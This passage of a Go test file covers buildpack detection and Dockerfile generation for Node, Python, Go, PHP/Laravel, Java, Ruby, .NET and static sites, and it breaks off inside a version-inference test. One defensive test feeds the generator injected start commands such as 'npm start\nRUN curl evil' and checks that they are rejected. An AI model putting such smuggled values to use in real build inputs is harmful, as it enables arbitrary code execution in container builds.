package buildpack

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestDetect(t *testing.T) {
	cases := []struct {
		name      string
		ctx       Context
		runtime   string
		method    string
		framework string
	}{
		{
			name:    "Dockerfile takes priority over everything",
			ctx:     Context{Files: []string{"Dockerfile", "go.mod", "package.json"}},
			runtime: "dockerfile", method: "dockerfile",
		},
		{
			name:    "custom dockerfile path",
			ctx:     Context{Files: []string{"docker/app.Dockerfile", "go.mod"}, DockerfilePath: "docker/app.Dockerfile"},
			runtime: "dockerfile", method: "dockerfile",
		},
		{
			name:    "compose file",
			ctx:     Context{Files: []string{"compose.yaml", "web/index.html"}},
			runtime: "compose", method: "compose",
		},
		{
			name:    "custom compose file",
			ctx:     Context{Files: []string{"docker-compose.prod.yml"}, ComposeFile: "docker-compose.prod.yml"},
			runtime: "compose", method: "compose",
		},
		{
			name:    "go module",
			ctx:     Context{Files: []string{"go.mod", "main.go"}},
			runtime: "go", method: "buildpack",
		},
		{
			name:    "rust cargo",
			ctx:     Context{Files: []string{"Cargo.toml", "src/main.rs"}},
			runtime: "rust", method: "buildpack",
		},
		{
			name:    "node next.js",
			ctx:     Context{Files: []string{"package.json", "next.config.ts", "app/page.tsx"}},
			runtime: "node", method: "buildpack", framework: "Next.js",
		},
		{
			name:    "bun lockfile",
			ctx:     Context{Files: []string{"package.json", "bun.lock"}},
			runtime: "bun", method: "buildpack",
		},
		{
			name:    "vite frontend",
			ctx:     Context{Files: []string{"package.json", "vite.config.ts", "index.html"}},
			runtime: "static", method: "buildpack", framework: "Vite",
		},
		{
			name:    "python requirements",
			ctx:     Context{Files: []string{"requirements.txt", "app.py"}},
			runtime: "python", method: "buildpack",
		},
		{
			name:    "django manage.py",
			ctx:     Context{Files: []string{"requirements.txt", "manage.py"}},
			runtime: "python", method: "buildpack", framework: "Django",
		},
		{
			name:    "php laravel",
			ctx:     Context{Files: []string{"composer.json", "artisan"}},
			runtime: "php", method: "buildpack", framework: "Laravel",
		},
		{
			name:    "java maven",
			ctx:     Context{Files: []string{"pom.xml"}},
			runtime: "java", method: "buildpack", framework: "Maven",
		},
		{
			name:    "java gradle",
			ctx:     Context{Files: []string{"build.gradle.kts"}},
			runtime: "java", method: "buildpack", framework: "Gradle",
		},
		{
			name:    "ruby rails",
			ctx:     Context{Files: []string{"Gemfile", "config/application.rb"}},
			runtime: "ruby", method: "buildpack", framework: "Rails",
		},
		{
			name:    "dotnet project",
			ctx:     Context{Files: []string{"App.csproj", "Program.cs"}},
			runtime: "dotnet", method: "buildpack", framework: "ASP.NET Core",
		},
		{
			name:    "static site",
			ctx:     Context{Files: []string{"index.html", "styles.css"}},
			runtime: "static", method: "buildpack", framework: "Static site",
		},
		{
			name:    "nothing recognisable",
			ctx:     Context{Files: []string{"README.md", "notes.txt"}},
			runtime: "unknown", method: "buildpack",
		},
		{
			name:    "manual runtime hint overrides detection",
			ctx:     Context{Files: []string{"go.mod", "index.html"}, RuntimeHint: "node"},
			runtime: "node", method: "buildpack",
		},
		{
			name:    "auto hint behaves like no hint",
			ctx:     Context{Files: []string{"go.mod"}, RuntimeHint: "auto"},
			runtime: "go", method: "buildpack",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := Detect(&tc.ctx)
			if got.Runtime != tc.runtime {
				t.Errorf("runtime = %q, want %q (reason: %s)", got.Runtime, tc.runtime, got.Reason)
			}
			if got.BuildMethod != tc.method {
				t.Errorf("build method = %q, want %q", got.BuildMethod, tc.method)
			}
			if got.Framework != tc.framework {
				t.Errorf("framework = %q, want %q", got.Framework, tc.framework)
			}
			if got.Reason == "" {
				t.Error("detection has an empty reason")
			}
		})
	}
}

func writeFiles(t *testing.T, files map[string]string) string {
	t.Helper()
	dir := t.TempDir()
	for name, content := range files {
		p := filepath.Join(dir, filepath.FromSlash(name))
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatalf("mkdir %s: %v", name, err)
		}
		if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
			t.Fatalf("write %s: %v", name, err)
		}
	}
	return dir
}

func TestBuildpackRuntimeDetails(t *testing.T) {
	cases := []struct {
		name        string
		files       map[string]string
		runtime     string
		framework   string
		publishDir  string
		wantContain []string
		wantAbsent  []string
	}{
		{
			name: "vite static frontend builds and serves dist with nginx",
			files: map[string]string{
				"package.json":   `{"name":"vite-app","scripts":{"build":"vite build","dev":"vite"},"devDependencies":{"vite":"^6.0.0"}}`,
				"vite.config.ts": "export default {}",
				"index.html":     `<div id="root"></div>`,
			},
			runtime: "static", framework: "Vite", publishDir: "dist",
			wantContain: []string{
				"FROM node:22-bookworm-slim AS build", "RUN npm install --no-audit --no-fund", "RUN npm run build",
				"FROM nginxinc/nginx-unprivileged:1-alpine AS runtime", "COPY --from=build --chown=1000:1000 /out /usr/share/nginx/html",
				"ENV PORT=3000",
			},
		},
		{
			name: "create react app uses build output",
			files: map[string]string{
				"package.json":      `{"name":"cra","scripts":{"build":"react-scripts build","start":"react-scripts start"},"dependencies":{"react-scripts":"5.0.1"}}`,
				"public/index.html": "<html></html>",
			},
			runtime: "static", framework: "Create React App", publishDir: "build",
			wantContain: []string{"FROM nginxinc/nginx-unprivileged:1-alpine AS runtime", "RUN npm run build"},
		},
		{
			name: "laravel builds assets, composer vendor and writable storage",
			files: map[string]string{
				"artisan":          "#!/usr/bin/env php",
				"composer.json":    `{"require":{"laravel/framework":"^11.0"}}`,
				"public/index.php": "<?php",
				"package.json":     `{"scripts":{"build":"vite build"},"devDependencies":{"vite":"^6.0.0"}}`,
				"vite.config.js":   "export default {}",
			},
			runtime: "php", framework: "Laravel", publishDir: "",
			wantContain: []string{
				"FROM node:22-bookworm-slim AS node", "FROM php:8.4-cli AS build",
				"COPY --from=node /usr/local/bin/ /usr/local/bin/", "COPY --from=node /usr/local/lib/node_modules/ /usr/local/lib/node_modules/",
				"COPY --from=composer:2 /usr/bin/composer /usr/local/bin/composer",
				"ENV COMPOSER_MEMORY_LIMIT=-1 COMPOSER_ALLOW_SUPERUSER=1 COREPACK_ENABLE_DOWNLOAD_PROMPT=0 NODE_OPTIONS=--max-old-space-size=2048",
				"RUN composer install --no-dev", "--no-scripts", "--ignore-platform-reqs",
				"RUN npm run build", "RUN rm -rf node_modules",
				"FROM php:8.4-cli AS runtime",
				"docker-php-ext-configure gd --with-jpeg --with-freetype", "pdo_mysql pdo_pgsql mbstring bcmath zip intl exif pcntl gd",
				"PHP_CLI_SERVER_WORKERS=4 COMPOSER_MEMORY_LIMIT=-1 COMPOSER_ALLOW_SUPERUSER=1",
				"COPY --from=build --chown=1000:1000 /app /app",
				"php artisan key:generate", "php artisan package:discover", "storage/app/public",
				"php artisan storage:link --no-interaction", "chown -R 1000:1000 storage bootstrap/cache",
				"RUN chown 1000:1000 /app", "ENV SESSION_DRIVER=file CACHE_STORE=file QUEUE_CONNECTION=sync",
				"cd public && exec php -S 0.0.0.0:3000 ../vendor/laravel/framework/src/Illuminate/Foundation/resources/server.php",
				"php artisan serve --host=0.0.0.0 --port=3000",
			},
			wantAbsent: []string{"AS assets", "AS vendor"},
		},
		{
			name: "plain php app without composer.json skips composer stage",
			files: map[string]string{
				"index.php": "<?php echo 'ok';",
			},
			runtime: "php", framework: "",
			wantContain: []string{"FROM php:8.4-cli AS runtime", "COPY --chown=1000:1000 . /app", "php -S 0.0.0.0:3000", "EXPOSE 3000"},
			wantAbsent:  []string{"AS build", "AS node", "COPY --from=build"},
		},
		{
			name: "laravel without frontend assets skips the node assets stage",
			files: map[string]string{
				"artisan":       "#!/usr/bin/env php",
				"composer.json": `{}`,
			},
			runtime: "php", framework: "Laravel",
			wantContain: []string{
				"FROM php:8.4-cli AS build", "COPY --from=composer:2 /usr/bin/composer /usr/local/bin/composer",
				"RUN composer install --no-dev", "FROM php:8.4-cli AS runtime",
				"COPY --from=build --chown=1000:1000 /app /app", "php artisan serve",
			},
			wantAbsent: []string{"AS node", "npm run build"},
		},
		{
			name: "python flask app starts with flask cli and ensures flask installed",
			files: map[string]string{
				"requirements.txt": "flask\n",
				"app.py":           "from flask import Flask\napp = Flask(__name__)\n",
			},
			runtime: "python", framework: "Flask",
			wantContain: []string{"FROM python:3.12-slim AS build", "pip install --no-cache-dir -r requirements.txt", "import flask", "flask --app app:app run --host=0.0.0.0 --port=3000", "RUN chown 1000:1000 /app"},
		},
		{
			name: "python fastapi in src uses app-dir and auto-installs framework",
			files: map[string]string{
				"pyproject.toml": "[project]\nname='api'\n",
				"src/main.py":    "from fastapi import FastAPI\napp = FastAPI()\n",
			},
			runtime: "python", framework: "FastAPI",
			wantContain: []string{"pip install --no-cache-dir .", "import fastapi, uvicorn", "uvicorn main:app --host 0.0.0.0 --port 3000 --app-dir src"},
		},
		{
			name: "python django runs manage.py with auto-installed django",
			files: map[string]string{
				"manage.py":        "#!/usr/bin/env python",
				"requirements.txt": "django\n",
			},
			runtime: "python", framework: "Django",
			wantContain: []string{"import django", "python manage.py runserver 0.0.0.0:3000 --noreload"},
		},
		{
			name: "node pnpm runtime has corepack available for start",
			files: map[string]string{
				"package.json":   `{"name":"web","scripts":{"start":"node server.js"},"packageManager":"pnpm@10.0.0"}`,
				"pnpm-lock.yaml": "lockfileVersion: '9.0'",
				"server.js":      "console.log('hi')",
			},
			runtime: "node", framework: "",
			wantContain: []string{"corepack enable && corepack prepare pnpm@latest --activate", "FROM node:22-bookworm-slim AS runtime", "pnpm run start"},
		},
		{
			name: "bun uses bun for build and start",
			files: map[string]string{
				"package.json": `{"name":"bun-app","scripts":{"build":"bun build ./index.ts --outdir ./dist","start":"bun run index.ts"}}`,
				"bun.lockb":    "binary",
				"index.ts":     "console.log('hi')",
			},
			runtime: "bun", framework: "",
			wantContain: []string{"FROM oven/bun:1-slim AS build", "RUN bun install", "RUN bun run build", "bun run start"},
		},
		{
			name: "go cmd layout selects main package",
			files: map[string]string{
				"go.mod":             "module example.com/app\n\ngo 1.23\n",
				"cmd/server/main.go": "package main\nfunc main() {}\n",
			},
			runtime: "go", framework: "",
			wantContain: []string{"go build -ldflags=\"-s -w\" -o /out/app ./cmd/server", "COPY --from=build /out/app /app/app"},
		},
		{
			name: "go web copies source assets and sets portal env",
			files: map[string]string{
				"go.mod":               "module example.com/web\n\ngo 1.24\n",
				"main.go":              "package main\nfunc main() {}\n",
				"templates/index.html": "<h1>hi</h1>\n",
				"static/css/style.css": "body{}\n",
			},
			runtime: "go", framework: "",
			wantContain: []string{
				"FROM golang:1.24-bookworm AS build",
				"COPY --from=build --chown=1000:1000 /src /app",
				"ENV PORT=3000 HOST=0.0.0.0",
				"CGO_ENABLED=0 GOOS=linux go build",
			},
		},
		{
			name: "go cgo project enables cgo",
			files: map[string]string{
				"go.mod":  "module example.com/sqlite\n\ngo 1.23\n\nrequire github.com/mattn/go-sqlite3 v1.14.22\n",
				"main.go": "package main\nimport _ \"github.com/mattn/go-sqlite3\"\nfunc main() {}\n",
			},
			runtime: "go", framework: "",
			wantContain: []string{"CGO_ENABLED=1 GOOS=linux go build"},
		},
		{
			name: "python telegram bot uses bot.py entry",
			files: map[string]string{
				"requirements.txt": "python-telegram-bot==21.6\npython-dotenv==1.0.1\n",
				"bot.py":           "import asyncio\nif __name__ == \"__main__\":\n    asyncio.run(main())\n",
			},
			runtime: "python", framework: "",
			wantContain: []string{"pip install --no-cache-dir -r requirements.txt", "CMD [\"sh\", \"-c\", \"exec python bot.py\"]"},
		},
		{
			name: "python automation script with __main__ guard is detected",
			files: map[string]string{
				"requirements.txt": "requests==2.32.3\n",
				"shop_auto.py":     "def run():\n    pass\n\nif __name__ == '__main__':\n    run()\n",
			},
			runtime: "python", framework: "",
			wantContain: []string{"CMD [\"sh\", \"-c\", \"exec python shop_auto.py\"]"},
		},
		{
			name: "python bot package uses python -m",
			files: map[string]string{
				"requirements.txt": "discord.py==2.4.0\n",
				"bot/__main__.py":  "from .main import main\nmain()\n",
				"bot/main.py":      "def main():\n    pass\n",
			},
			runtime: "python", framework: "",
			wantContain: []string{"CMD [\"sh\", \"-c\", \"exec python -m bot\"]"},
		},
		{
			name: "python playwright bot bakes chromium and runtime libs",
			files: map[string]string{
				"requirements.txt": "playwright==1.49.0\nrequests==2.32.3\n",
				"bot.py":           "from playwright.sync_api import sync_playwright\nif __name__ == \"__main__\":\n    pass\n",
			},
			runtime: "python", framework: "",
			wantContain: []string{
				"ENV PLAYWRIGHT_BROWSERS_PATH=/ms-playwright",
				"RUN python -m playwright install chromium",
				"COPY --from=build /ms-playwright /ms-playwright",
				"libnss3",
				"CMD [\"sh\", \"-c\", \"exec python bot.py\"]",
			},
		},
		{
			name: "node bot without start script uses bot.js",
			files: map[string]string{
				"package.json": `{"name":"shop-bot","dependencies":{"telegraf":"^4.16.0"}}`,
				"bot.js":       "console.log('bot running');\n",
			},
			runtime: "node", framework: "",
			wantContain: []string{"RUN npm install --no-audit --no-fund", "CMD [\"sh\", \"-c\", \"exec node bot.js\"]"},
		},
		{
			name: "node worker without start script uses worker.js",
			files: map[string]string{
				"package.json": `{"name":"orders-worker","dependencies":{"bullmq":"^5.0.0"}}`,
				"worker.js":    "console.log('worker running');\n",
			},
			runtime: "node", framework: "",
			wantContain: []string{"CMD [\"sh\", \"-c\", \"exec node worker.js\"]"},
		},
		{
			name: "dotnet publishes first csproj found in nested folders",
			files: map[string]string{
				"src/App/App.csproj": "<Project></Project>",
				"src/App/Program.cs": "Console.WriteLine();",
			},
			runtime: "dotnet", framework: "ASP.NET Core",
			wantContain: []string{"dotnet publish", "-name '*.csproj'", "FROM mcr.microsoft.com/dotnet/aspnet:8.0 AS runtime"},
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			dir := writeFiles(t, tc.files)
			files := make([]string, 0, len(tc.files))
			for name := range tc.files {
				files = append(files, name)
			}
			ctx := &Context{Dir: dir, Files: files, Port: 3000}
			det := Detect(ctx)
			if det.Runtime != tc.runtime {
				t.Fatalf("runtime = %q, want %q (%s)", det.Runtime, tc.runtime, det.Reason)
			}
			if det.Framework != tc.framework {
				t.Fatalf("framework = %q, want %q", det.Framework, tc.framework)
			}
			if tc.publishDir != "" && det.PublishDirectory != tc.publishDir {
				t.Fatalf("publish dir = %q, want %q", det.PublishDirectory, tc.publishDir)
			}
			df, err := GenerateDockerfile(ctx)
			if err != nil {
				t.Fatalf("GenerateDockerfile: %v", err)
			}
			for _, want := range tc.wantContain {
				if !strings.Contains(df, want) {
					t.Errorf("generated Dockerfile missing %q:\n%s", want, df)
				}
			}
			for _, absent := range tc.wantAbsent {
				if strings.Contains(df, absent) {
					t.Errorf("generated Dockerfile must not contain %q:\n%s", absent, df)
				}
			}
		})
	}
}

func TestGenerateDockerfileRejectsCommandInjection(t *testing.T) {
	dir := writeFiles(t, map[string]string{
		"go.mod":  "module example.com/app\n\ngo 1.23\n",
		"main.go": "package main\nfunc main() {}\n",
	})
	files := []string{"go.mod", "main.go"}
	for _, bad := range []string{"npm start\nRUN curl evil", "npm start\r\nRUN evil", strings.Repeat("a", 2100)} {
		ctx := &Context{Dir: dir, Files: files, Port: 3000, StartCommand: bad}
		if _, err := GenerateDockerfile(ctx); err == nil {
			t.Errorf("GenerateDockerfile accepted unsafe command %q", bad[:min(len(bad), 40)])
		}
	}
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}

func TestGenerateDockerfileForRuntimes(t *testing.T) {
	cases := []struct {
		runtime     string
		files       map[string]string
		extra       func(*Context)
		wantContain []string
	}{
		{
			runtime: "node",
			files: map[string]string{
				"package.json":    `{"name":"web","main":"server.js","scripts":{"start":"node server.js"},"packageManager":"pnpm@10.0.0"}`,
				"pnpm-lock.yaml":  "lockfileVersion: '9.0'",
				"next.config.mjs": "export default {}",
			},
			wantContain: []string{"FROM node:22-bookworm-slim AS build", "pnpm", "FROM node:22-bookworm-slim AS runtime", "EXPOSE 3000", "CMD ["},
		},
		{
			runtime: "python",
			files: map[string]string{
				"requirements.txt": "fastapi\nuvicorn\n",
				"main.py":          "from fastapi import FastAPI\napp = FastAPI()\n",
			},
			wantContain: []string{"FROM python:3.12-slim", "uvicorn", "EXPOSE 3000"},
		},
		{
			runtime: "go",
			files: map[string]string{
				"go.mod":  "module example.com/app\n\ngo 1.23\n",
				"main.go": "package main\nfunc main() {}\n",
			},
			wantContain: []string{"FROM golang:1.23-bookworm AS build", "FROM debian:bookworm-slim AS runtime", "go build", "CMD [\"/app/app\"]"},
		},
		{
			runtime: "rust",
			files: map[string]string{
				"Cargo.toml":  "[package]\nname = \"my-service\"\nversion = \"0.1.0\"\n",
				"src/main.rs": "fn main() {}\n",
			},
			wantContain: []string{"FROM rust:1-bookworm AS build", "target/release/my-service", "FROM debian:bookworm-slim AS runtime"},
		},
		{
			runtime: "static",
			files: map[string]string{
				"index.html": "<h1>Hello</h1>\n",
				"app.css":    "body{}\n",
			},
			wantContain: []string{"FROM nginxinc/nginx-unprivileged:1-alpine AS runtime", "COPY --chown=1000:1000 . /usr/share/nginx/html", "/etc/nginx/conf.d/default.conf", "listen 3000;", "ENV PORT=3000"},
		},
		{
			runtime: "php",
			files: map[string]string{
				"composer.json":    `{"require":{"laravel/framework":"^11.0"}}`,
				"artisan":          "#!/usr/bin/env php",
				"public/index.php": "<?php",
			},
			wantContain: []string{"FROM php:", "composer", "EXPOSE 3000"},
		},
		{
			runtime: "java",
			files: map[string]string{
				"pom.xml": "<project></project>",
			},
			wantContain: []string{"FROM maven:3-eclipse-temurin-21 AS build", "FROM eclipse-temurin:21-jre AS runtime", ".jar"},
		},
		{
			runtime: "ruby",
			files: map[string]string{
				"Gemfile":               "source 'https://rubygems.org'\n",
				"config/application.rb": "module App; end\n",
			},
			wantContain: []string{"FROM ruby:3.3-slim AS build", "bundle install", "rails server"},
		},
		{
			runtime: "dotnet",
			files: map[string]string{
				"App.csproj": "<Project></Project>",
				"Program.cs": "Console.WriteLine();",
			},
			wantContain: []string{"FROM mcr.microsoft.com/dotnet/sdk:8.0 AS build", "FROM mcr.microsoft.com/dotnet/aspnet:8.0 AS runtime", "ASPNETCORE_URLS=http://+:3000"},
		},
		{
			runtime: "bun",
			files: map[string]string{
				"package.json": `{"name":"bun-app","scripts":{"start":"bun run index.ts"}}`,
				"bun.lockb":    "binary",
			},
			wantContain: []string{"FROM oven/bun:1-slim AS build", "bun install"},
		},
	}
	for _, tc := range cases {
		t.Run(tc.runtime, func(t *testing.T) {
			dir := writeFiles(t, tc.files)
			files := make([]string, 0, len(tc.files))
			for name := range tc.files {
				files = append(files, name)
			}
			ctx := &Context{Dir: dir, Files: files, Port: 3000}
			det := Detect(ctx)
			if det.BuildMethod != "buildpack" {
				t.Fatalf("expected buildpack detection, got %s (%s)", det.BuildMethod, det.Reason)
			}
			df, err := GenerateDockerfile(ctx)
			if err != nil {
				t.Fatalf("GenerateDockerfile: %v", err)
			}
			if strings.HasPrefix(df, "# syntax=") || strings.Contains(df, "# syntax=docker") {
				t.Error("generated Dockerfile must not require pulling an external syntax frontend image")
			}
			for _, want := range tc.wantContain {
				if !strings.Contains(df, want) {
					t.Errorf("generated Dockerfile missing %q:\n%s", want, df)
				}
			}
			if !strings.Contains(df, "FROM ") {
				t.Error("generated Dockerfile has no FROM instruction")
			}
		})
	}
}

func listFiles(t *testing.T, dir string) []string {
	t.Helper()
	var out []string
	err := filepath.WalkDir(dir, func(p string, d os.DirEntry, err error) error {
		if err != nil || d.IsDir() {
			return err
		}
		rel, rerr := filepath.Rel(dir, p)
		if rerr != nil {
			return rerr
		}
		out = append(out, filepath.ToSlash(rel))
		return nil
	})
	if err != nil {
		t.Fatalf("walk %s: %v", dir, err)
	}
	return out
}

func generateForFiles(t *testing.T, files map[string]string) (Detection, string, error) {
	t.Helper()
	dir := writeFiles(t, files)
	ctx := &Context{Dir: dir, Files: listFiles(t, dir), Port: 3000}
	det := Detect(ctx)
	df, err := GenerateDockerfile(ctx)
	return det, df, err
}

func TestFrameworkDetectionAndStartCommands(t *testing.T) {
	t.Run("sveltekit adapter-node is a Node server started with node build", func(t *testing.T) {
		det, df, err := generateForFiles(t, map[string]string{
			"package.json":            `{"name":"sk","devDependencies":{"@sveltejs/kit":"^2.15.0","@sveltejs/adapter-node":"^5.2.0","vite":"^6.0.0"}}`,
			"svelte.config.js":        "import adapter from '@sveltejs/adapter-node';\nexport default { kit: { adapter: adapter() } };\n",
			"vite.config.js":          "export default {};\n",
			"src/routes/+page.svelte": "<h1>hi</h1>",
		})
		if err != nil {
			t.Fatalf("GenerateDockerfile: %v", err)
		}
		if det.Runtime != "node" || det.Framework != "SvelteKit" {
			t.Fatalf("detected %s / %s, want node / SvelteKit", det.Runtime, det.Framework)
		}
		if !strings.Contains(df, `CMD ["sh", "-c", "exec node build"]`) {
			t.Errorf("expected `node build` start command, got:\n%s", df)
		}
		if strings.Contains(df, "nginx") {
			t.Errorf("adapter-node app must not be served by nginx:\n%s", df)
		}
	})

	t.Run("sveltekit adapter-static is a static site", func(t *testing.T) {
		det, df, err := generateForFiles(t, map[string]string{
			"package.json":            `{"name":"sk","devDependencies":{"@sveltejs/kit":"^2.15.0","@sveltejs/adapter-static":"^3.0.0","vite":"^6.0.0"}}`,
			"svelte.config.js":        "import adapter from '@sveltejs/adapter-static';\nexport default { kit: { adapter: adapter() } };\n",
			"vite.config.js":          "export default {};\n",
			"src/routes/+page.svelte": "<h1>hi</h1>",
		})
		if err != nil {
			t.Fatalf("GenerateDockerfile: %v", err)
		}
		if det.Runtime != "static" || det.Framework != "SvelteKit" || det.PublishDirectory != "build" {
			t.Fatalf("detected %s / %s / %s, want static / SvelteKit / build", det.Runtime, det.Framework, det.PublishDirectory)
		}
		if !strings.Contains(df, "FROM nginxinc/nginx-unprivileged:1-alpine AS runtime") {
			t.Errorf("static SvelteKit must use nginx:\n%s", df)
		}
	})

	t.Run("next.js static export is served by nginx from out/", func(t *testing.T) {
		det, df, err := generateForFiles(t, map[string]string{
			"package.json":    `{"name":"nx","dependencies":{"next":"15.1.6","react":"19.0.0","react-dom":"19.0.0"},"scripts":{"build":"next build","start":"next start"}}`,
			"next.config.mjs": "const nextConfig = {\n  output: 'export',\n  images: { unoptimized: true },\n};\nexport default nextConfig;\n",
			"app/page.js":     "export default function Home() { return <h1>hi</h1>; }\n",
		})
		if err != nil {
			t.Fatalf("GenerateDockerfile: %v", err)
		}
		if det.Runtime != "static" || det.Framework != "Next.js" || det.PublishDirectory != "out" {
			t.Fatalf("detected %s / %s / %s, want static / Next.js / out", det.Runtime, det.Framework, det.PublishDirectory)
		}
		if !strings.Contains(df, "FROM nginxinc/nginx-unprivileged:1-alpine AS runtime") || strings.Contains(df, "next start") {
			t.Errorf("static export should be built with next build and served by nginx:\n%s", df)
		}
	})

	t.Run("next.js server build stays a Node app; commented export is ignored", func(t *testing.T) {
		det, df, err := generateForFiles(t, map[string]string{
			"package.json":    `{"name":"nx","dependencies":{"next":"15.1.6"},"scripts":{"build":"next build","start":"next start"}}`,
			"next.config.mjs": "const nextConfig = {\n  // output: 'export',\n};\nexport default nextConfig;\n",
			"app/page.js":     "export default function Home() { return <h1>hi</h1>; }\n",
		})
		if err != nil {
			t.Fatalf("GenerateDockerfile: %v", err)
		}
		if det.Runtime != "node" || det.Framework != "Next.js" {
			t.Fatalf("detected %s / %s, want node / Next.js", det.Runtime, det.Framework)
		}
		if !strings.Contains(df, "npm run start") {
			t.Errorf("expected npm run start command:\n%s", df)
		}
	})

	t.Run("nuxt without start script runs the built server entry", func(t *testing.T) {
		det, df, err := generateForFiles(t, map[string]string{
			"package.json": `{"name":"nuxt-app","dependencies":{"nuxt":"^3.15.0"},"scripts":{"build":"nuxt build","dev":"nuxt dev"}}`,
		})
		if err != nil {
			t.Fatalf("GenerateDockerfile: %v", err)
		}
		if det.Runtime != "node" || det.Framework != "Nuxt" {
			t.Fatalf("detected %s / %s, want node / Nuxt", det.Runtime, det.Framework)
		}
		if !strings.Contains(df, "exec node .output/server/index.mjs") {
			t.Errorf("expected Nuxt output entry as start command:\n%s", df)
		}
	})
}

// Filament / Tailwind themes import files from Composer's vendor/ directory and
// Vite plugins may call `php artisan`, so the asset build must run in a stage
// that has both the Composer install and a PHP + Node toolchain.
func TestLaravelAssetBuildSeesComposerVendor(t *testing.T) {
	det, df, err := generateForFiles(t, map[string]string{
		"artisan":               "#!/usr/bin/env php",
		"composer.json":         `{"require":{"php":"^8.2","laravel/framework":"^11.0","filament/filament":"^3.3"}}`,
		"public/index.php":      "<?php",
		"package.json":          `{"scripts":{"build":"vite build"},"devDependencies":{"vite":"^5.4.0"}}`,
		"vite.config.js":        "export default {};",
		"tailwind.config.js":    "module.exports = { presets: [require('./vendor/filament/support/tailwind.config.preset')] };\n",
		"resources/css/app.css": "@import \"../../../../vendor/filament/filament/resources/css/theme.css\";\n",
	})
	if err != nil {
		t.Fatalf("GenerateDockerfile: %v", err)
	}
	if det.Runtime != "php" || det.Framework != "Laravel" {
		t.Fatalf("detected %s / %s, want php / Laravel", det.Runtime, det.Framework)
	}
	if !strings.Contains(df, "FROM php:8.2-cli AS build") {
		t.Errorf("assets build stage must use the app's PHP version (from composer.json):\n%s", df)
	}
	composerIdx := strings.Index(df, "RUN composer install --no-dev")
	buildIdx := strings.Index(df, "RUN npm run build")
	if composerIdx < 0 || buildIdx < 0 {
		t.Fatalf("missing composer install or npm build step:\n%s", df)
	}
	if composerIdx > buildIdx {
		t.Errorf("composer install must run before npm run build so vendor/ exists:\n%s", df)
	}
	if strings.Count(df, "COPY . .") != 1 {
		t.Errorf("source should be copied once into the shared build stage:\n%s", df)
	}
	for _, want := range []string{
		"COPY --from=node /usr/local/bin/ /usr/local/bin/",
		"COPY --from=node /usr/local/lib/node_modules/ /usr/local/lib/node_modules/",
		"COPY --from=composer:2 /usr/bin/composer /usr/local/bin/composer",
		"COPY --from=build --chown=1000:1000 /app /app",
		"docker-php-ext-install -j\"$(nproc)\" intl zip",
		"COMPOSER_MEMORY_LIMIT=-1", "NODE_OPTIONS=--max-old-space-size=2048", "PHP_CLI_SERVER_WORKERS=4",
	} {
		if !strings.Contains(df, want) {
			t.Errorf("generated Dockerfile missing %q:\n%s", want, df)
		}
	}
	for _, absent := range []string{"AS assets", "AS vendor", "FROM node:22-bookworm-slim AS build"} {
		if strings.Contains(df, absent) {
			t.Errorf("generated Dockerfile must not contain %q:\n%s", absent, df)
		}
	}
}

func TestPythonDetectionAndInstallVariants(t *testing.T) {
	t.Run("fastapi app object with a custom variable name in a subdirectory", func(t *testing.T) {
		det, df, err := generateForFiles(t, map[string]string{
			"requirements.txt": "fastapi\nuvicorn\n",
			"app/__init__.py":  "",
			"app/main.py":      "from fastapi import FastAPI\napi = FastAPI(title='x')\n@api.get('/')\ndef root():\n    return {}\n",
		})
		if err != nil {
			t.Fatalf("GenerateDockerfile: %v", err)
		}
		if det.Framework != "FastAPI" {
			t.Fatalf("framework = %q, want FastAPI", det.Framework)
		}
		if !strings.Contains(df, "uvicorn main:api --host 0.0.0.0 --port 3000 --app-dir app") {
			t.Errorf("expected custom FastAPI variable in start command:\n%s", df)
		}
	})

	t.Run("flask application factory in a subdirectory", func(t *testing.T) {
		det, df, err := generateForFiles(t, map[string]string{
			"requirements.txt": "flask\n",
			"app/__init__.py":  "",
			"app/main.py":      "from flask import Flask\ndef create_app():\n    return Flask(__name__)\n",
		})
		if err != nil {
			t.Fatalf("GenerateDockerfile: %v", err)
		}
		if det.Framework != "Flask" {
			t.Fatalf("framework = %q, want Flask", det.Framework)
		}
		if !strings.Contains(df, "flask --app app.main:create_app run --host=0.0.0.0 --port=3000") {
			t.Errorf("expected flask factory reference in start command:\n%s", df)
		}
	})

	t.Run("pipenv installs into the copied virtualenv and tolerates a missing lockfile", func(t *testing.T) {
		_, df, err := generateForFiles(t, map[string]string{
			"Pipfile": "[[source]]\nurl = \"https://pypi.org/simple\"\n[packages]\nflask = \"*\"\n",
			"app.py":  "from flask import Flask\napp = Flask(__name__)\n",
		})
		if err != nil {
			t.Fatalf("GenerateDockerfile: %v", err)
		}
		if !strings.Contains(df, "if [ -f Pipfile.lock ]; then pipenv install --deploy --system; else pipenv install --system --skip-lock; fi") {
			t.Errorf("pipenv install step should handle missing Pipfile.lock:\n%s", df)
		}
	})
}

func TestRubyStartCommandPrefersConfigRu(t *testing.T) {
	det, df, err := generateForFiles(t, map[string]string{
		"Gemfile":   "source 'https://rubygems.org'\ngem 'sinatra'\n",
		"app.rb":    "require 'sinatra/base'\nclass App < Sinatra::Base\nend\n",
		"config.ru": "require_relative 'app'\nrun App\n",
	})
	if err != nil {
		t.Fatalf("GenerateDockerfile: %v", err)
	}
	if det.Runtime != "ruby" {
		t.Fatalf("runtime = %q, want ruby", det.Runtime)
	}
	if !strings.Contains(df, `CMD ["sh", "-c", "exec bundle exec rackup -o 0.0.0.0 -p 3000"]`) {
		t.Errorf("expected rackup via config.ru, got:\n%s", df)
	}
	if strings.Contains(df, "exec bundle exec ruby app.rb") {
		t.Errorf("app.rb must not be started when config.ru is present:\n%s", df)
	}
	// Without config.ru the plain app.rb entrypoint is still used.
	_, df2, err := generateForFiles(t, map[string]string{
		"Gemfile": "source 'https://rubygems.org'\ngem 'sinatra'\n",
		"app.rb":  "require 'sinatra'\nget('/') { 'hi' }\n",
	})
	if err != nil {
		t.Fatalf("GenerateDockerfile: %v", err)
	}
	if !strings.Contains(df2, "exec bundle exec ruby app.rb") {
		t.Errorf("expected ruby app.rb start command:\n%s", df2)
	}
}

func TestVersionInferenceFromProjectFiles(t *testing.T) {
	cases := []struct {
		name     string
		files    map[string]string
		contains string
		absent   string
	}{
		{
			name:     "node .nvmrc",
